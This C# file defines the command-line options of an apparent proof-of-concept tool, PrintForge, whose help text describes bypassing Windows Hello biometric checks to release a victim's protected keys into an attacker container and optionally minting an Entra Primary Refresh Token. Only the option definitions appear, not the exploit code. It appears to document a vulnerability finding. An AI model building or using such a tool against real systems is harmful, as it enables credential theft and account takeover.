using CommandLine;

namespace PrintForge {

    [Verb("attack", isDefault: true, HelpText =
        "Release a victim's Windows Hello SEK without BioIso, the sensor, or " +
        "WbioSrvc.  Imports the victim's SecureBio SecretStore into a throwaway " +
        "attacker container, makes NgcIso sign its own SecureBio authorisation " +
        "over the victim's SEK-wrap nonce, and feeds that self-minted blob back " +
        "to AuthenticateProtector(type=7).  On success the victim's cache-tier " +
        "private keys are released into the attacker's container — proving " +
        "Finding E (VULN-PASS2.md).")]
    internal class Options {

        [Option("victim-container", Required = true,
            HelpText = "Victim's Ngc container GUID (from " +
                       @"%WINDIR%\ServiceProfiles\LocalService\AppData\Local\Microsoft\Ngc\). " +
                       "Must have a SecureBio enrolment — see the `info` verb.")]
        public string VictimContainerGuid { get; set; }

        [Option("prt", Required = false, Default = false,
            HelpText = "After releasing the SEK, find the victim's Entra (Azure AD) key, " +
                       "sign a PRT assertion with it via the minted ticket, and request a " +
                       "Primary Refresh Token from login.microsoftonline.com.  Requires the " +
                       "machine to be Entra-joined and the victim to have an Entra key.")]
        public bool Prt { get; set; }

        [Option("prt-out", Required = false,
            HelpText = "Optional path to write the raw PRT JSON response to.")]
        public string PrtOut { get; set; }

        [Option('v', "verbose", Default = false, HelpText = "Print per-step diagnostics.")]
        public bool Verbose { get; set; }
    }

    [Verb("info", HelpText =
        "List every Ngc container under %WINDIR%\\ServiceProfiles\\LocalService\\" +
        "AppData\\Local\\Microsoft\\Ngc\\ with SID, account name, and whether a " +
        "SecureBio (Windows Hello fingerprint) enrolment is present.  Pick a " +
        "container with BIO=yes for --victim-container.")]
    internal class InfoOptions {
    }
}
